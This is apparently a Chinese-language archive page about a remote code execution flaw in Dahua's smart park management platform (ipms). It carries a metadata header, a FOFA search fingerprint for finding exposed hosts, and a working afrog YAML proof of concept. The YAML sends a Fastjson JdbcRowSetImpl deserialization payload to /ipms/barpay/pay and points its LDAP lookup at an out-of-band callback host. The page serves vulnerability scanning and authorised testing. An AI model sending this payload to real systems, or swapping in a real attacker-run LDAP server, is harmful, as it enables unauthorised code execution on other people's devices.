---
title: 'dahua-ipms-rce: 大华智慧园区综合管理平台 ipms 远程代码执行漏洞'
cve: ''
severity: 高危
type: ''
vendor: 大华
product: 大华智慧园区综合管理平台
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/dahua-ipms-rce.yaml
biupoc_url: https://poc.biu.life/ti/AlqNt0Sz3YTZMYzyJoJ9HNwaWN_S67qNBY9xr4dqFPTEZpPhHi2-cm-ewDhw8cljZjxjLYWaVC7qFXAWYXaW_sWBWCPqSFodr4gsJKgkKjyd0GxdVVGn_SzKq-cMmZA9jIHjCbkFgSiOXDp6GA
references:
- https://github.com/adysec/POC/blob/main/wpoc/%E5%A4%A7%E5%8D%8E/%E5%A4%A7%E5%8D%8E%E6%99%BA%E6%85%A7%E5%9B%AD%E5%8C%BA%E7%BB%BC%E5%90%88%E7%AE%A1%E7%90%86%E5%B9%B3%E5%8F%B0ipms%E6%8E%A5%E5%8F%A3%E5%AD%98%E5%9C%A8%E8%BF%9C%E7%A8%8B%E4%BB%A3%E7%A0%81%E6%89%A7%E8%A1%8C%E6%BC%8F%E6%B4%9E.md
- https://blog.nsfocus.net/dahua/
- https://x.threatbook.com/v5/article?threatInfoID=46450
- https://stack.chaitin.com/poc/detail/3448
- https://stack.chaitin.com/poc/detail/3537
- https://www.ddpoc.com/poc/DVB-2023-5008.html
- https://cn-sec.com/archives/2789151.html
- https://www.secevery.com/toBugInfo?id=1802974542482808833
---

# dahua-ipms-rce: 大华智慧园区综合管理平台 ipms 远程代码执行漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/AlqNt0Sz3YTZMYzyJoJ9HNwaWN_S67qNBY9xr4dqFPTEZpPhHi2-cm-ewDhw8cljZjxjLYWaVC7qFXAWYXaW_sWBWCPqSFodr4gsJKgkKjyd0GxdVVGn_SzKq-cMmZA9jIHjCbkFgSiOXDp6GA) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：大华智慧园区综合管理平台
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

fof: body="/WPMS"

## PoC

```yaml
id: dahua-ipms-rce

info:
  name: 大华智慧园区综合管理平台 ipms 远程代码执行漏洞
  author: zan8in
  severity: critical
  verified: true
  description: |-
    fof: body="/WPMS"
  tags: dahua,rce
  created: 2023/09/04

set:
  oob: oob()
  oobDNS: oob.DNS
rules:
  r0:
    request:
      method: POST
      path: /ipms/barpay/pay
      headers:
        Content-Type: application/json
      body: |
        {"@type": "com.sun.rowset.JdbcRowSetImpl", "dataSourceName": "ldap://{{oobDNS}}}", "autoCommit": true}
    expression: oobCheck(oob, oob.ProtocolDNS, 3)
expression: r0()
```

独立文件：[`pocs/2025/2025_dahua-ipms-rce-大华智慧园区综合管理平台-ipms-远程代码执行漏洞.yaml`](../../pocs/2025/2025_dahua-ipms-rce-大华智慧园区综合管理平台-ipms-远程代码执行漏洞.yaml)


## 参考链接

- 来源：https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/dahua-ipms-rce.yaml
- https://github.com/adysec/POC/blob/main/wpoc/%E5%A4%A7%E5%8D%8E/%E5%A4%A7%E5%8D%8E%E6%99%BA%E6%85%A7%E5%9B%AD%E5%8C%BA%E7%BB%BC%E5%90%88%E7%AE%A1%E7%90%86%E5%B9%B3%E5%8F%B0ipms%E6%8E%A5%E5%8F%A3%E5%AD%98%E5%9C%A8%E8%BF%9C%E7%A8%8B%E4%BB%A3%E7%A0%81%E6%89%A7%E8%A1%8C%E6%BC%8F%E6%B4%9E.md
- https://blog.nsfocus.net/dahua/
- https://x.threatbook.com/v5/article?threatInfoID=46450
- https://stack.chaitin.com/poc/detail/3448
- https://stack.chaitin.com/poc/detail/3537
- https://www.ddpoc.com/poc/DVB-2023-5008.html
- https://cn-sec.com/archives/2789151.html
- https://www.secevery.com/toBugInfo?id=1802974542482808833
